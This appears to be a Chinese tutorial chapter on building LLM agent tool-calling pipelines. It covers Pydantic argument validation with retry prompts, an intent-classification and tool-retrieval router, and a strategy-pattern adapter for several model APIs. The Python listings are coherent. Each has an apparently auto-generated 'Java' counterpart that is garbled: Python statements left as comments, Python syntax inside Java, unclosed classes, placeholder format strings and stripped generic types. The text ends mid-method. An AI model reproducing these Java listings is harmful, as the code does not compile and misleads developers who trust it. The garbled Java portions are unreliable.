from pydantic import BaseModel, Field, ValidationError
from typing import Optional
from datetime import datetime

# ===== 工具参数的 Pydantic 模型 =====

class WeatherParams(BaseModel):
    city: str = Field(..., description="城市名称", min_length=1, max_length=50)
    date: Optional[str] = Field(
        None, 
        description="日期，格式 YYYY-MM-DD",
        pattern=r"^\d{4}-\d{2}-\d{2}$"  # 正则约束格式
    )

class PythonExecParams(BaseModel):
    code: str = Field(..., description="Python代码", min_length=1)
    timeout: Optional[int] = Field(30, description="超时秒数", ge=1, le=300)

class SearchParams(BaseModel):
    query: str = Field(..., description="搜索关键词", min_length=1, max_length=200)
    max_results: Optional[int] = Field(5, description="最大结果数", ge=1, le=20)

# ===== 验证 + 错误处理 + 重提示 =====

class StructuredToolCaller:
    """结构化工具调用：验证 → 执行 → 重试"""
    
    PARAM_MODELS = {
        "get_weather": WeatherParams,
        "run_python": PythonExecParams,
        "web_search": SearchParams,
    }
    
    MAX_RETRIES = 2
    
    def call_tool(self, tool_name: str, raw_arguments: str, 
                  llm_client, tool_executor) -> dict:
        """完整的结构化调用流程"""
        
        for attempt in range(self.MAX_RETRIES + 1):
            # ① 尝试解析和验证参数
            try:
                args_dict = json.loads(raw_arguments)
                validated = self.PARAM_MODELS[tool_name](**args_dict)
                # 验证通过 → 执行
                result = tool_executor(tool_name, validated.model_dump())
                return {"success": True, "result": result}
                
            except json.JSONDecodeError as e:
                error_msg = f"参数JSON格式错误: {e}"
            except ValidationError as e:
                # ② Pydantic 校验失败 → 收集具体错误
                error_msg = self._format_validation_error(e)
            
            # ③ 校验失败 → 重提示 LLM 修正参数
            if attempt < self.MAX_RETRIES:
                print(f"⚠️ 参数校验失败（第{attempt+1}次）: {error_msg}")
                correction_prompt = f"""你上一次调用工具 {tool_name} 的参数有错误：
{error_msg}
请重新生成正确的函数调用参数。注意遵守以下约束：
{self._get_constraints(tool_name)}"""
                raw_arguments = llm_client.chat(correction_prompt)
            else:
                # 超过重试次数 → 返回错误
                return {"success": False, "error": error_msg}
    
    def _format_validation_error(self, e: ValidationError) -> str:
        """将 Pydantic 错误格式化为 LLM 可理解的提示"""
        errors = []
        for err in e.errors():
            field = ".".join(str(loc) for loc in err["loc"])
            errors.append(f"字段 '{field}': {err['msg']} (当前值: {err.get('input', '未提供')})")
        return "\n".join(errors)
    
    def _get_constraints(self, tool_name: str) -> str:
        """返回工具的参数约束描述（给 LLM 的修正指引）"""
        model = self.PARAM_MODELS[tool_name]
        constraints = []
        for name, field in model.model_fields.items():
            desc = field.description or ""
            if field.is_required():
                desc += " [必填]"
            constraints.append(f"  {name} ({field.annotation}): {desc}")
        return "\n".join(constraints)

# ===== 使用示例 =====

caller = StructuredToolCaller()

# LLM 生成了错误参数: city 传了空字符串，date 格式不对
raw_args = '{"city": "", "date": "2026/07/02"}'

result = caller.call_tool("get_weather", raw_args, llm_client, weather_executor)

# 第1次: Pydantic 校验失败
#   ⚠️ 参数校验失败（第1次）: 
#   字段 'city': String should have at least 1 character (当前值: )
#   字段 'date': String should match pattern ^\d{4}-\d{2}-\d{2}$ (当前值: 2026/07/02)
# → 重提示 LLM → LLM 修正为 '{"city": "北京", "date": "2026-07-02"}'
# 第2次: 验证通过 → 执行成功
```

```java
import java.util.*;
import java.util.concurrent.*;
import java.util.regex.*;
import java.io.*;

    // from pydantic import BaseModel, Field, ValidationError
    // from typing import Optional
    // from datetime import datetime

    // ===== 工具参数的 Pydantic 模型 =====

public class WeatherParams {
        // Python: city: str = Field(..., description="城市名称", min_length=1, max_length=50)
        // Python: date: Optional[str] = Field(
        // Python: None,
        // Python: description="日期，格式 YYYY-MM-DD",
        // Python: pattern=r"^\d{4}-\d{2}-\d{2}$"  # 正则约束格式
        // Python: )

public class PythonExecParams {
        // Python: code: str = Field(..., description="Python代码", min_length=1)
        // Python: timeout: Optional[int] = Field(30, description="超时秒数", ge=1, le=300)

public class SearchParams {
        // Python: query: str = Field(..., description="搜索关键词", min_length=1, max_length=200)
        // Python: max_results: Optional[int] = Field(5, description="最大结果数", ge=1, le=20)

    // ===== 验证 + 错误处理 + 重提示 =====

public class StructuredToolCaller {

        // Python: PARAM_MODELS = {
        // Python: "get_weather": WeatherParams,
        // Python: "run_python": PythonExecParams,
        // Python: "web_search": SearchParams,
        // Python: }

        // Python: MAX_RETRIES = 2

        // Python: def call_tool(self, tool_name: str, raw_arguments: str,
        // Python: llm_client, tool_executor) -> dict:

        for (var attempt : range(self.MAX_RETRIES + 1)) {
    // ① 尝试解析和验证参数
        // Python: try:
        // Python: args_dict = json.loads(raw_arguments)
        // Python: validated = self.PARAM_MODELS[tool_name](**args_dict)
    // 验证通过 → 执行
        // Python: result = tool_executor(tool_name, validated.model_dump())
        return {"success": true, "result": result};

        // Python: except json.JSONDecodeError as e:
        // Python: error_msg = f"参数JSON格式错误: {e}"
        // Python: except ValidationError as e:
    // ② Pydantic 校验失败 → 收集具体错误
        // Python: error_msg = self._format_validation_error(e)

    // ③ 校验失败 → 重提示 LLM 修正参数
        if (attempt < self.MAX_RETRIES) {
        System.out.println(String.format("$1"));
        // Python: correction_prompt = f"""你上一次调用工具 {tool_name} 的参数有错误：
        // Python: {error_msg}
        // Python: 请重新生成正确的函数调用参数。注意遵守以下约束：
        // Python: {self._get_constraints(tool_name)}"""
        // Python: raw_arguments = llm_client.chat(correction_prompt)
        } else {
    // 超过重试次数 → 返回错误
        return {"success": false, "error": error_msg};

        // Python: def _format_validation_error(self, e: ValidationError) -> str:
        // Python: errors = []
        for (var err : e.errors()) {
        // Python: field = ".".join(str(loc) for loc in err["loc"])
        // Python: errors.append(f"字段 '{field}': {err['msg']} (当前值: {err.get('input', '未提供')})")
        return "\n".join(errors);

        // Python: def _get_constraints(self, tool_name: str) -> str:
        // Python: model = self.PARAM_MODELS[tool_name]
        // Python: constraints = []
        // Python: for name, field in model.model_fields.items():
        // Python: desc = field.description or ""
        if (field.is_required()) {
        // Python: desc += " [必填]"
        // Python: constraints.append(f"  {name} ({field.annotation}): {desc}")
        return "\n".join(constraints);

    // ===== 使用示例 =====

        // Python: caller = StructuredToolCaller()

    // LLM 生成了错误参数: city 传了空字符串，date 格式不对
        // Python: raw_args = '{"city": "", "date": "2026/07/02"}'

        // Python: result = caller.call_tool("get_weather", raw_args, llm_client, weather_executor)

    // 第1次: Pydantic 校验失败
    // ⚠️ 参数校验失败（第1次）:
    // 字段 'city': String should have at least 1 character (当前值: )
    // 字段 'date': String should match pattern ^\d{4}-\d{2}-\d{2}$ (当前值: 2026/07/02)
    // → 重提示 LLM → LLM 修正为 '{"city": "北京", "date": "2026-07-02"}'
    // 第2次: 验证通过 → 执行成功
    }
}
```

### 输出格式约束技巧

🔧 强制结构化输出的5种技巧

**① JSON Schema 约束**

Function Calling 自带的 JSON Schema 描述参数类型。最基础也是最有效的约束。

**② Pydantic 双重验证**

LLM 输出 → JSON Schema 格式校验 → Pydantic 语义校验（正则、范围、必填）。两层过滤，几乎杜绝格式错误。

**③ 参数枚举约束**

对有限选项的参数使用 `enum`。如单位参数只允许 \["metric", "imperial"\]，LLM 不会输出奇怪值。

**④ 错误重提示循环**

校验失败时不直接报错，而是把具体错误信息反馈给 LLM，让它自行修正。最多重试 2~3 次，成功率极高。

**⑤ 降级兜底**

重试次数用尽后，用默认值填充缺失参数或跳过可选参数。不让一个格式错误导致整个 Agent 流程中断。

## 14.9 实战：构建智能工具路由系统

把 9.10~9.13 的概念串起来，构建一个完整的 **意图识别 → 工具检索 → 工具调用 → 结果压缩 → 结构化验证** 全链路 Agent。

```mermaid
flowchart TD
    n_user["用户请求"]
    n_intent["意图识别<br/>分类+拆解"]
    n_retrieve["Tool RAG<br/>检索候选工具"]
    n_llm_select["LLM 选择<br/>具体工具+参数"]
    n_validate["Pydantic<br/>参数验证"]
    n_retry["重提示LLM<br/>修正参数"]
    n_execute["执行<br/>工具函数"]
    n_compress["压缩上下文"]
    n_response["生成响应"]
    n_output["输出结果"]
    n_user --> n_intent
    n_intent --> n_retrieve
    n_retrieve --> n_llm_select
    n_llm_select --> n_validate
    n_validate -->|验证通过| n_execute
    n_validate -->|验证失败| n_retry
    n_retry -->|修正后重选| n_llm_select
    n_execute --> n_compress
    n_compress --> n_response
    n_response --> n_output
```

```python
"""
SmartToolRouter: 意图识别 → 工具检索 → 参数验证 → 执行 → 结果压缩 全链路
"""
import json
import uuid
from typing import List, Dict, Any, Optional
from enum import Enum
from pydantic import BaseModel, ValidationError

# ===== 9.10 意图识别 =====

class IntentType(Enum):
    INFO_QUERY = "信息获取"
    CODE_EXEC = "代码执行"
    FILE_OP = "文件操作"
    COMM_INTERACT = "通信交互"

class Intent(BaseModel):
    type: IntentType
    text: str
    target: str
    priority: int = 0
    depends_on: Optional[List[str]] = None

class IntentClassifier:
    """意图分类器 — 使用 LLM 做意图识别"""
    
    INTENT_PROMPT = """分析以下用户请求的意图，返回JSON：
请求: "{query}"
请识别：
1. 意图类型: 信息获取/代码执行/文件操作/通信交互
2. 具体目标: 用户想要什么
3. 是否包含多个意图(复合请求)，如有则拆解

返回格式:
{"intents": [{"type": "类型", "text": "原文片段", "target": "目标", "priority": 优先级数字}]}
如果意图间有依赖关系，在depends_on中指明前置意图的target。"""

    def classify(self, query: str, llm_client) -> List[Intent]:
        prompt = self.INTENT_PROMPT.format(query=query)
        response = llm_client.chat(prompt)
        parsed = json.loads(response)
        intents = [Intent(**i) for i in parsed["intents"]]
        return intents

# ===== 9.11 Tool RAG =====

class ToolRAG:
    """向量检索工具描述"""
    
    def __init__(self, vector_store, all_tools: List[Dict]):
        self.vector_store = vector_store
        self.all_tools = all_tools
        # 注册所有工具描述到向量库
        for tool in all_tools:
            text = self._tool_to_text(tool)
            self.vector_store.upsert(tool["function"]["name"], text)
    
    def _tool_to_text(self, tool: Dict) -> str:
        f = tool["function"]
        text = f"{f['name']}: {f['description']}"
        for pname, pinfo in f.get("parameters", {}).get("properties", {}).items():
            text += f" | {pname}({pinfo.get('type','')}): {pinfo.get('description','')}"
        return text
    
    def retrieve(self, query: str, top_k: int = 5) -> List[Dict]:
        """根据意图检索最相关的工具"""
        results = self.vector_store.search(query, top_k=top_k)
        tool_names = [r["id"] for r in results]
        return [t for t in self.all_tools if t["function"]["name"] in tool_names]

# ===== 9.13 结构化验证 =====

# 定义参数模型（按工具）
class WeatherParams(BaseModel):
    city: str
    date: Optional[str] = None

class SearchParams(BaseModel):
    query: str
    max_results: Optional[int] = 5

class PythonParams(BaseModel):
    code: str
    timeout: Optional[int] = 30

PARAM_MODELS = {
    "get_weather": WeatherParams,
    "web_search": SearchParams,
    "run_python": PythonParams,
}

# ===== 9.12 结果压缩 =====

class ResultCompressor:
    """工具结果压缩"""
    
    KEY_FIELDS = {
        "get_weather": ["temperature", "description", "wind_speed"],
        "web_search": ["title", "snippet", "url"],
        "run_python": ["stdout"],
    }
    MAX_CHARS = 500
    
    def compress(self, tool_name: str, result: Any) -> Dict:
        keys = self.KEY_FIELDS.get(tool_name, [])
        compressed = {}
        if isinstance(result, dict) and keys:
            for k in keys:
                if k in result:
                    val = str(result[k])
                    compressed[k] = val[:self.MAX_CHARS] if len(val) > self.MAX_CHARS else val
        else:
            compressed["summary"] = str(result)[:self.MAX_CHARS]
        compressed["_meta"] = {
            "tool": tool_name, 
            "ref_id": str(uuid.uuid4())  # 用于向量库归档引用
        }
        return compressed

# ===== 全链路路由 =====

class SmartToolRouter:
    """智能工具路由系统 — 全链路"""
    
    def __init__(self, llm_client, vector_store, all_tools, tool_executor):
        self.llm = llm_client
        self.intent_classifier = IntentClassifier()
        self.tool_rag = ToolRAG(vector_store, all_tools)
        self.result_compressor = ResultCompressor()
        self.tool_executor = tool_executor
        self.max_retries = 2
    
    def process(self, user_query: str) -> str:
        """完整处理流程"""
        
        # ① 意图识别
        intents = self.intent_classifier.classify(user_query, self.llm)
        print(f"[意图识别] 检测到 {len(intents)} 个意图:")
        for i, intent in enumerate(intents):
            print(f"  {i+1}. {intent.type.value} → {intent.target}")
        
        # ② 按意图检索候选工具
        all_relevant_tools = []
        for intent in intents:
            tools = self.tool_rag.retrieve(intent.target, top_k=3)
            all_relevant_tools.extend(tools)
        # 去重
        seen = set()
        unique_tools = []
        for t in all_relevant_tools:
            name = t["function"]["name"]
            if name not in seen:
                seen.add(name)
                unique_tools.append(t)
        
        print(f"[工具检索] 命中 {len(unique_tools)} 个候选工具: {[t['function']['name'] for t in unique_tools]}")
        
        # ③ 让 LLM 在候选工具中选择 + 生成参数
        # 只传候选工具描述（JIT策略），而非全部工具
        tool_call_results = []
        for intent in intents:
            # 按意图过滤最相关工具
            intent_tools = self.tool_rag.retrieve(intent.target, top_k=3)
            
            # LLM 选择工具和参数
            llm_response = self.llm.call_with_tools(
                messages=[{"role": "user", "content": intent.text}],
                tools=intent_tools
            )
            
            if not llm_response.tool_calls:
                # LLM 认为不需要工具 → 直接回答
                tool_call_results.append({
                    "intent": intent.type.value,
                    "direct_answer": llm_response.content
                })
                continue
            
            # ④ 结构化验证 + 执行 + 重试
            for tool_call in llm_response.tool_calls:
                result = self._execute_with_validation(
                    tool_call.function.name,
                    tool_call.function.arguments
                )
                
                # ⑤ 结果压缩
                compressed = self.result_compressor.compress(
                    tool_call.function.name, result
                )
                tool_call_results.append({
                    "intent": intent.type.value,
                    "tool": tool_call.function.name,
                    "result": compressed
                })
        
        # ⑥ LLM 整合所有结果，生成自然语言回答
        final_prompt = f"""用户原始请求: {user_query}
以下是为您收集的工具调用结果:
{json.dumps(tool_call_results, ensure_ascii=False)}
请整合这些结果，给用户一个清晰有用的回答。"""
        
        final_answer = self.llm.chat(final_prompt)
        return final_answer
    
    def _execute_with_validation(self, tool_name: str, raw_args: str) -> Any:
        """参数验证 → 执行 → 重试"""
        param_model = PARAM_MODELS.get(tool_name)
        
        for attempt in range(self.max_retries + 1):
            try:
                args_dict = json.loads(raw_args)
                if param_model:
                    validated = param_model(**args_dict)
                    args_dict = validated.model_dump()
                return self.tool_executor(tool_name, args_dict)
                
            except (json.JSONDecodeError, ValidationError) as e:
                if attempt < self.max_retries:
                    error_detail = str(e)
                    correction = self.llm.chat(
                        f"工具 {tool_name} 参数校验失败: {error_detail}\n"
                        f"请修正参数，确保符合约束。"
                    )
                    raw_args = correction
                else:
                    return {"error": f"参数校验失败（已重试{self.max_retries}次）: {str(e)}"}

# ===== 运行 =====

router = SmartToolRouter(
    llm_client=my_llm,
    vector_store=my_vector_db,
    all_tools=ALL_50_TOOLS,
    tool_executor=execute_tool_function
)

answer = router.process("帮我搜索最新的AI论文并用Python分析引用趋势")
# [意图识别] 检测到 2 个意图:
#   1. 信息获取 → 最新的AI论文
#   2. 代码执行 → 分析引用趋势
# [工具检索] 命中 4 个候选工具: ['web_search', 'news_api', 'run_python', 'sql_executor']
# → 参数验证通过 → 执行 → 结果压缩 → 整合回答
```

```java
import java.util.*;
import java.util.concurrent.*;
import java.util.regex.*;
import java.io.*;

        // Python: SmartToolRouter: 意图识别 → 工具检索 → 参数验证 → 执行 → 结果压缩 全链路
    // import json
    // import uuid
    // from typing import List, Dict, Any, Optional
    // from enum import Enum
    // from pydantic import BaseModel, ValidationError

    // ===== 9.10 意图识别 =====

public class IntentType {
        // Python: INFO_QUERY = "信息获取"
        // Python: CODE_EXEC = "代码执行"
        // Python: FILE_OP = "文件操作"
        // Python: COMM_INTERACT = "通信交互"

public class Intent {
        // Python: type: IntentType
        // Python: text: str
        // Python: target: str
        // Python: priority: int = 0
        // Python: depends_on: Optional[List[str]] = None

public class IntentClassifier {

        // Python: INTENT_PROMPT = """分析以下用户请求的意图，返回JSON：
        // Python: 请求: "{query}"
        // Python: 请识别：
        // Python: 1. 意图类型: 信息获取/代码执行/文件操作/通信交互
        // Python: 2. 具体目标: 用户想要什么
        // Python: 3. 是否包含多个意图(复合请求)，如有则拆解

        // Python: 返回格式:
        // Python: {"intents": [{"type": "类型", "text": "原文片段", "target": "目标", "priority": 优先级数字}]}
        // Python: 如果意图间有依赖关系，在depends_on中指明前置意图的target。"""

        // Python: def classify(self, query: str, llm_client) -> List[Intent]:
        // Python: prompt = self.INTENT_PROMPT.format(query=query)
        // Python: response = llm_client.chat(prompt)
        // Python: parsed = json.loads(response)
        // Python: intents = [Intent(**i) for i in parsed["intents"]]
        return intents;

    // ===== 9.11 Tool RAG =====

public class ToolRAG {

    public ToolRAG(vector_store, all_toolsList<Dict>) {
        // Python: self.vector_store = vector_store
        // Python: self.all_tools = all_tools
    // 注册所有工具描述到向量库
        for (var tool : all_tools) {
        // Python: text = self._tool_to_text(tool)
        // Python: self.vector_store.upsert(tool["function"]["name"], text)

        // Python: def _tool_to_text(self, tool: Dict) -> str:
        // Python: f = tool["function"]
        // Python: text = f"{f['name']}: {f['description']}"
        // Python: for pname, pinfo in f.get("parameters", {}).get("properties", {}).items():
        // Python: text += f" | {pname}({pinfo.get('type','')}): {pinfo.get('description','')}"
        return text;

        // Python: def retrieve(self, query: str, top_k: int = 5) -> List[Dict]:
        // Python: results = self.vector_store.search(query, top_k=top_k)
        // Python: tool_names = [r["id"] for r in results]
        return [t for t in self.all_tools if t["function"]["name"] in tool_names];

    // ===== 9.13 结构化验证 =====

    // 定义参数模型（按工具）
public class WeatherParams {
        // Python: city: str
        // Python: date: Optional[str] = None

public class SearchParams {
        // Python: query: str
        // Python: max_results: Optional[int] = 5

public class PythonParams {
        // Python: code: str
        // Python: timeout: Optional[int] = 30

        // Python: PARAM_MODELS = {
        // Python: "get_weather": WeatherParams,
        // Python: "web_search": SearchParams,
        // Python: "run_python": PythonParams,
        // Python: }

    // ===== 9.12 结果压缩 =====

public class ResultCompressor {

        // Python: KEY_FIELDS = {
        // Python: "get_weather": ["temperature", "description", "wind_speed"],
        // Python: "web_search": ["title", "snippet", "url"],
        // Python: "run_python": ["stdout"],
        // Python: }
        // Python: MAX_CHARS = 500

        // Python: def compress(self, tool_name: str, result: Any) -> Dict:
        // Python: keys = self.KEY_FIELDS.get(tool_name, [])
        // Python: compressed = {}
        if (isinstance(result, dict) && keys) {
        for (var k : keys) {
        if (k in result) {
        // Python: val = str(result[k])
        // Python: compressed[k] = val[:self.MAX_CHARS] if len(val) > self.MAX_CHARS else val
        } else {
        // Python: compressed["summary"] = str(result)[:self.MAX_CHARS]
        // Python: compressed["_meta"] = {
        // Python: "tool": tool_name,
        // Python: "ref_id": str(uuid.uuid4())  # 用于向量库归档引用
        // Python: }
        return compressed;

    // ===== 全链路路由 =====

public class SmartToolRouter {

    public SmartToolRouter(llm_client, vector_store, all_tools, tool_executor) {
        // Python: self.llm = llm_client
        // Python: self.intent_classifier = IntentClassifier()
        // Python: self.tool_rag = ToolRAG(vector_store, all_tools)
        // Python: self.result_compressor = ResultCompressor()
        // Python: self.tool_executor = tool_executor
        // Python: self.max_retries = 2

        // Python: def process(self, user_query: str) -> str:

    // ① 意图识别
        // Python: intents = self.intent_classifier.classify(user_query, self.llm)
        System.out.println(String.format("$1"));
        // Python: for i, intent in enumerate(intents):
        System.out.println(String.format("$1"));

    // ② 按意图检索候选工具
        // Python: all_relevant_tools = []
        for (var intent : intents) {
        // Python: tools = self.tool_rag.retrieve(intent.target, top_k=3)
        // Python: all_relevant_tools.extend(tools)
    // 去重
        // Python: seen = set()
        // Python: unique_tools = []
        for (var t : all_relevant_tools) {
        // Python: name = t["function"]["name"]
        if (name !in seen) {
        // Python: seen.add(name)
        // Python: unique_tools.append(t)

        System.out.println(String.format("$1"));

    // ③ 让 LLM 在候选工具中选择 + 生成参数
    // 只传候选工具描述（JIT策略），而非全部工具
        // Python: tool_call_results = []
        for (var intent : intents) {
    // 按意图过滤最相关工具
        // Python: intent_tools = self.tool_rag.retrieve(intent.target, top_k=3)

    // LLM 选择工具和参数
        // Python: llm_response = self.llm.call_with_tools(
        // Python: messages=[{"role": "user", "content": intent.text}],
        // Python: tools=intent_tools
        // Python: )

        if (!llm_response.tool_calls) {
    // LLM 认为不需要工具 → 直接回答
        // Python: tool_call_results.append({
        // Python: "intent": intent.type.value,
        // Python: "direct_answer": llm_response.content
        // Python: })
        continue;

    // ④ 结构化验证 + 执行 + 重试
        for (var tool_call : llm_response.tool_calls) {
        // Python: result = self._execute_with_validation(
        // Python: tool_call.function.name,
        // Python: tool_call.function.arguments
        // Python: )

    // ⑤ 结果压缩
        // Python: compressed = self.result_compressor.compress(
        // Python: tool_call.function.name, result
        // Python: )
        // Python: tool_call_results.append({
        // Python: "intent": intent.type.value,
        // Python: "tool": tool_call.function.name,
        // Python: "result": compressed
        // Python: })

    // ⑥ LLM 整合所有结果，生成自然语言回答
        // Python: final_prompt = f"""用户原始请求: {user_query}
        // Python: 以下是为您收集的工具调用结果:
        // Python: {json.dumps(tool_call_results, ensure_ascii=False)}
        // Python: 请整合这些结果，给用户一个清晰有用的回答。"""

        // Python: final_answer = self.llm.chat(final_prompt)
        return final_answer;

        // Python: def _execute_with_validation(self, tool_name: str, raw_args: str) -> Any:
        // Python: param_model = PARAM_MODELS.get(tool_name)

        for (var attempt : range(self.max_retries + 1)) {
        // Python: try:
        // Python: args_dict = json.loads(raw_args)
        if (param_model) {
        // Python: validated = param_model(**args_dict)
        // Python: args_dict = validated.model_dump()
        return self.tool_executor(tool_name, args_dict);

        // Python: except (json.JSONDecodeError, ValidationError) as e:
        if (attempt < self.max_retries) {
        // Python: error_detail = str(e)
        // Python: correction = self.llm.chat(
        // Python: f"工具 {tool_name} 参数校验失败: {error_detail}\n"
        // Python: f"请修正参数，确保符合约束。"
        // Python: )
        // Python: raw_args = correction
        } else {
        return {"error": f"参数校验失败（已重试{self.max_retries}次）: {str(e)}"};

    // ===== 运行 =====

        // Python: router = SmartToolRouter(
        // Python: llm_client=my_llm,
        // Python: vector_store=my_vector_db,
        // Python: all_tools=ALL_50_TOOLS,
        // Python: tool_executor=execute_tool_function
        // Python: )

        // Python: answer = router.process("帮我搜索最新的AI论文并用Python分析引用趋势")
    // [意图识别] 检测到 2 个意图:
    // 1. 信息获取 → 最新的AI论文
    // 2. 代码执行 → 分析引用趋势
    // [工具检索] 命中 4 个候选工具: ['web_search', 'news_api', 'run_python', 'sql_executor']
    // → 参数验证通过 → 执行 → 结果压缩 → 整合回答
    }
}
```

## 14.10 多协议适配层：一套代码兼容所有模型

不同 LLM 厂商的 API 协议各不相同——OpenAI 用 `messages` 数组，Anthropic 用 `system + messages` 分离，Ollama 用 `prompt` 字段，OpenAI Responses API 用 `input` 字段。如果 Agent 代码直接绑定某一协议，切换模型意味着大规模重写。

### 14.10.1 协议差异全景

🔌 四大主流 API 协议对比

| 协议 | 厂商 | 消息字段 | 工具调用 | 流式格式 |
| --- | --- | --- | --- | --- |
| Chat Completions | OpenAI / DeepSeek / Qwen | `messages[]` | `tools[].function` | `data: {choices[0].delta}` |
| Messages API | Anthropic Claude | `system + messages[]` | `tools[] + tool_use block` | `event: content_block_delta` |
| Responses API | OpenAI (2025+) | `input` (字符串/数组) | `tools[].type` (内置+自定义) | `response.output_text.delta` |
| Generate API | Ollama / vLLM | `prompt` 或 `messages[]` | 支持 OpenAI 兼容模式 | 逐 Token 流式 |

### 14.10.2 ProtocolStrategy 适配模式

WaLiCode 采用 **策略模式（Strategy Pattern）** 实现多协议适配——定义统一接口，每个协议一个实现类，运行时动态切换：

```python
from abc import ABC, abstractmethod
from typing import Any
import json

class ProtocolStrategy(ABC):
    """协议适配层抽象接口"""

    @abstractmethod
    def build_request(self, messages: list[dict], tools: list[dict] = None,
                      system: str = None, **kwargs) -> dict:
        """将统一格式转换为目标协议格式"""
        pass

    @abstractmethod
    def parse_response(self, response: dict) -> dict:
        """将目标协议响应解析为统一格式"""
        pass

    @abstractmethod
    def parse_tool_call(self, response: dict) -> list[dict]:
        """提取工具调用信息"""
        pass

    @abstractmethod
    def parse_stream_chunk(self, chunk: str) -> dict:
        """解析流式响应块"""
        pass

class OpenAIProtocol(ProtocolStrategy):
    """OpenAI Chat Completions 协议"""

    def build_request(self, messages, tools=None, system=None, **kwargs):
        msgs = messages.copy()
        if system:
            msgs = [{"role": "system", "content": system}] + msgs
        body = {"model": kwargs.get("model", "ai-4o"), "messages": msgs}
        if tools:
            body["tools"] = [{"type": "function", "function": t} for t in tools]
        return body

    def parse_response(self, response):
        return {
            "content": response["choices"][0]["message"]["content"],
            "role": response["choices"][0]["message"]["role"],
            "finish_reason": response["choices"][0]["finish_reason"]
        }

    def parse_tool_call(self, response):
        msg = response["choices"][0]["message"]
        if not msg.get("tool_calls"):
            return []
        return [
            {"id": tc["id"], "name": tc["function"]["name"],
             "args": json.loads(tc["function"]["arguments"])}
            for tc in msg["tool_calls"]
        ]

    def parse_stream_chunk(self, chunk):
        data = json.loads(chunk.removeprefix("data: ").strip())
        delta = data["choices"][0].get("delta", {})
        return {"content": delta.get("content", ""),
                "tool_call": delta.get("tool_calls", None)}

class AnthropicProtocol(ProtocolStrategy):
    """Anthropic Messages API 协议"""

    def build_request(self, messages, tools=None, system=None, **kwargs):
        body = {
            "model": kwargs.get("model", "claude-sonnet-4-20250514"),
            "messages": messages,
            "max_tokens": kwargs.get("max_tokens", 4096)
        }
        if system:
            body["system"] = system
        if tools:
            body["tools"] = [
                {"name": t["name"], "description": t["description"],
                 "input_schema": t["parameters"]} for t in tools
            ]
        return body

    def parse_response(self, response):
        content_blocks = response.get("content", [])
        text = "".join(b.get("text", "") for b in content_blocks if b["type"] == "text")
        return {"content": text, "role": "assistant",
                "finish_reason": response.get("stop_reason", "")}

    def parse_tool_call(self, response):
        return [
            {"id": b["id"], "name": b["name"],
             "args": b.get("input", {})}
            for b in response.get("content", []) if b["type"] == "tool_use"
        ]

    def parse_stream_chunk(self, chunk):
        # Anthropic SSE: event: content_block_delta
        if chunk.startswith("data: "):
            data = json.loads(chunk[6:])
            if data.get("type") == "content_block_delta":
                delta = data.get("delta", {})
                return {"content": delta.get("text", ""),
                        "tool_call": None}
        return {"content": "", "tool_call": None}

class ResponsesProtocol(ProtocolStrategy):
    """OpenAI Responses API (2025+) 协议"""

    def build_request(self, messages, tools=None, system=None, **kwargs):
        # Responses API 使用 input 字段
        body = {
            "model": kwargs.get("model", "ai-4.1"),
            "input": messages,  # 直接使用 messages 数组
        }
        if system:
            body["instructions"] = system
        if tools:
            body["tools"] = tools  # 支持内置工具类型
        return body

    def parse_response(self, response):
        return {
            "content": response.get("output_text", ""),
            "role": "assistant",
            "finish_reason": response.get("status", "completed")
        }

    def parse_tool_call(self, response):
        calls = []
        for item in response.get("output", []):
            if item.get("type") == "function_call":
                calls.append({
                    "id": item.get("call_id"),
                    "name": item.get("name"),
                    "args": json.loads(item.get("arguments", "{}"))
                })
        return calls

    def parse_stream_chunk(self, chunk):
        data = json.loads(chunk.removeprefix("data: ").strip())
        etype = data.get("type", "")
        if etype == "response.output_text.delta":
            return {"content": data.get("delta", ""), "tool_call": None}
        return {"content": "", "tool_call": None}

class OllamaProtocol(ProtocolStrategy):
    """Ollama 本地模型协议"""

    def build_request(self, messages, tools=None, system=None, **kwargs):
        body = {
            "model": kwargs.get("model", "llama3.2"),
            "messages": messages,
            "stream": kwargs.get("stream", False),
            "format": "json" if kwargs.get("json_mode") else None
        }
        if system and not any(m["role"] == "system" for m in messages):
            body["messages"] = [{"role": "system", "content": system}] + messages
        return body

    def parse_response(self, response):
        return {
            "content": response.get("message", {}).get("content", ""),
            "role": "assistant",
            "finish_reason": "stop"
        }

    def parse_tool_call(self, response):
        # Ollama 通过 OpenAI 兼容模式支持工具调用
        return []

    def parse_stream_chunk(self, chunk):
        data = json.loads(chunk)
        return {"content": data.get("message", {}).get("content", ""),
                "tool_call": None}

# === 协议注册中心 ===
PROTOCOLS = {
    "openai": OpenAIProtocol(),
    "anthropic": AnthropicProtocol(),
    "responses": ResponsesProtocol(),
    "ollama": OllamaProtocol(),
}

def get_protocol(name: str) -> ProtocolStrategy:
    """根据协议名获取适配器，切换模型零成本"""
    if name not in PROTOCOLS:
        raise ValueError(f"Unknown protocol: {name}. Supported: {list(PROTOCOLS.keys())}")
    return PROTOCOLS[name]

# === 使用示例：一行切换模型 ===
protocol = get_protocol("anthropic")  # 切到 Claude
request = protocol.build_request(
    messages=[{"role": "user", "content": "你好"}],
    system="你是一个助手",
    model="claude-sonnet-4-20250514"
)
# 切到 OpenAI 只需改一行
protocol = get_protocol("openai")
request = protocol.build_request(
    messages=[{"role": "user", "content": "你好"}],
    system="你是一个助手",
    model="ai-4.1"
)
```

```java
import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.databind.JsonNode;
import java.util.*;

// 协议适配层抽象接口
interface ProtocolStrategy {
    Map buildRequest(List> messages,
                                     List> tools,
                                     String system, Map opts);
    Map parseResponse(Map response);
    List> parseToolCall(Map response);
}

// OpenAI Chat Completions 协议
class OpenAIProtocol implements ProtocolStrategy {
    private final ObjectMapper mapper = new ObjectMapper();

    @Override
    public Map buildRequest(List> messages,
                                            List> tools,
                                            String system, Map opts) {
        List> msgs = new ArrayList<>();
        if (system != null && !system.isEmpty()) {
            msgs.add(Map.of("role", "system", "content", system));
        }
        for (Map m : messages) {
            msgs.add(new HashMap<>(m));
        }
        Map body = new HashMap<>();
        body.put("model", "ai-4.1");
        body.put("messages", msgs);
        if (tools != null && !tools.isEmpty()) {
            List> toolDefs = new ArrayList<>();
            for (Map t : tools) {
                toolDefs.add(Map.of("type", "function", "function", t));
            }
            body.put("tools", toolDefs);
        }
        return body;
    }

    @Override
    @SuppressWarnings("unchecked")
    public Map parseResponse(Map response) {
        List> choices = (List>) response.get("choices");
        Map msg = (Map) choices.get(0).get("message");
        return Map.of(
            "content", msg.getOrDefault("content", ""),
            "role", msg.getOrDefault("role", "assistant"),
